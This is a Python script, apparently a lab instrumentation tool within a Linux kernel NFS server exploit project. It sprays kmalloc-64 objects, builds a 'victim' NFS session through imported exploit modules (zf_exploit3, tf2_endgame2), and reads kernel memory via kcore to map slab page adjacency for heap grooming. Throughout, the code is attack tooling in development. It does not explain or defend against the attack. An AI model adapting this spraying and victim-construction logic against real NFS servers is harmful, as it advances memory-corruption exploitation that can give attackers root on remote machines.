#!/usr/bin/env python3
"""order_probe: kcore-instrumented single victim. Reports the physical page
neighbourhood of the victim slot page X and the exact pages of every conn on
the victim session (se_conns walk). Purpose: understand/force page+1=k64.

Root + kcore (lab instrumented run only). Knobs: OP_SAC, OP_GUARD, OP_FIX64.
"""
import os
import struct
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
FIX = int(os.environ.get("OP_FIX64", "2600"))
os.environ["TF_KC"] = "1"
os.environ.setdefault("TF_QUIET", "1")
os.environ["SAC"] = os.environ.get("OP_SAC", "1")
os.environ["GUARD"] = os.environ.get("OP_GUARD", "1")
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, "/home/lab/nfs2root/experiments")
import tf2_endgame2 as T   # noqa: E402
import zf_exploit3 as Z    # noqa: E402
import e1_tmpbuf as E      # noqa: E402

K = T.KCX
TAG = int(os.environ.get("OP_TAG", "0x4f500000"), 0)


def page_info(pg):
    try:
        p = K.page(pg)
    except Exception:                                    # noqa: BLE001
        return "unmapped", None
    if not p or (p["inuse"] == 0 and p["objects"] == 0):
        return "free/pt", p
    known = {42: "k96", 64: "k64", 32: "k128", 21: "k192", 16: "k256",
             8: "k512", 4: "k1k", 2: "k2k", 1: "k4k", 512: "k8",
             256: "k16", 128: "k32"}
    return known.get(p["objects"], "obj%d" % p["objects"]), p


def content(pg):
    try:
        mem = K.read(pg, 0x1000)
    except Exception:                                    # noqa: BLE001
        return dict(err=1)
    canon = sum(1 for i in range(0, 0xFF8, 8)
                if 0xFFFF800000000000 <=
                struct.unpack_from("<Q", mem, i)[0] < 0xFFFFFF0000000000)
    return dict(canon=canon, nz=sum(1 for b in mem if b),
                q0=[hex(struct.unpack_from("<Q", mem, i)[0])
                    for i in range(0, 24, 8)])


def find_magic(tag):
    out = []
    magic = struct.pack("<I", tag)
    for lo, hi, off in T.SEGS:
        if not (0xffff800000000000 <= lo < 0xffffc00000000000):
            continue
        if hi - lo > 0x400000000:
            continue
        a = lo
        while a < hi and len(out) < 64:
            n = min(1 << 25, hi - a)
            T.KCF.seek(off + (a - lo))
            try:
                data = T.KCF.read(n)
            except OSError:
                a += n
                continue
            pos = data.find(magic)
            while pos >= 0 and len(out) < 64:
                v = a + pos
                if v % 0x40 == 0 and data[pos + 4:pos + 8] == b"\x01\x00\x00\x00":
                    out.append(v)
                pos = data.find(magic, pos + 1)
            a += n - 0x40
    return out


def walk_conns(sl):
    head = sl + 0x98                      # se_conns list_head
    out = []
    try:
        p = K.q(head)
    except Exception:                                    # noqa: BLE001
        return out
    for _ in range(300):
        if p == head or not (0xFFFF800000000000 <= p < 0xFFFFFF0000000000):
            break
        out.append(p)
        try:
            p = K.q(p)                    # cn_persession.next at +0
        except Exception:                                # noqa: BLE001
            break
    return out


def main():
    ch = T._new_chain()
    ch.fill96(why="order_probe")
    _s, made = E.spray_names(ch, FIX, tag=TAG, sock=ch.cn) if FIX else (None, 0)
    print("[op] fill96 done, names %d free64=%s" %
          (made, E.slab_free("kmalloc-64")), flush=True)
    sid = T.build_victim(ch, None, index=96)
    sl = K.sess(sid)
    print("[op] sid=%s sess=%s" % (sid.hex()[:12],
                                   "None" if sl is None else hex(sl)),
          flush=True)
    if sl:
        slots = [K.q(sl + 176 + 8 * i) for i in range(42)]
        X = slots[0] & ~0xFFF
        single = len({a & ~0xFFF for a in slots})
        print("[op] X=%#x slot0off=%#x pages=%d" %
              (X, slots[0] & 0xFFF, single), flush=True)
        print("[op] sess page=%#x cls=%s" %
              (sl & ~0xFFF, page_info(sl & ~0xFFF)[0]), flush=True)
        for d in range(-4, 5):
            cls, p = page_info(X + d * 0x1000)
            print("[op] X%+d %#x cls=%s p=%s c=%s" %
                  (d, X + d * 0x1000, cls, p, content(X + d * 0x1000)),
                  flush=True)
        conns = walk_conns(sl)
        pg = {}
        for c in conns:
            pg.setdefault(c & ~0xFFF, []).append(c & 0xFFF)
        print("[op] conns=%d pages=%d" % (len(conns), len(pg)), flush=True)
        for p in sorted(pg):
            cls, _ = page_info(p)
            print("[op] connpage %#x d=%+d cls=%s n=%d offs=%s" %
                  (p, (p - X) // 0x1000, cls, len(pg[p]),
                   [hex(o) for o in sorted(pg[p])[:6]]), flush=True)
    if FIX:
        addrs = find_magic(TAG)
        pgs = sorted({a & ~0xFFF for a in addrs})
        print("[op] names=%d pages=%d relative=%s" %
              (len(addrs), len(pgs),
               [("%+d" % (((p - X) // 0x1000))) for p in pgs[:12]]
               if sl else []), flush=True)
    T._drop_chain(ch)
    return 0


if __name__ == "__main__":
    sys.exit(main())
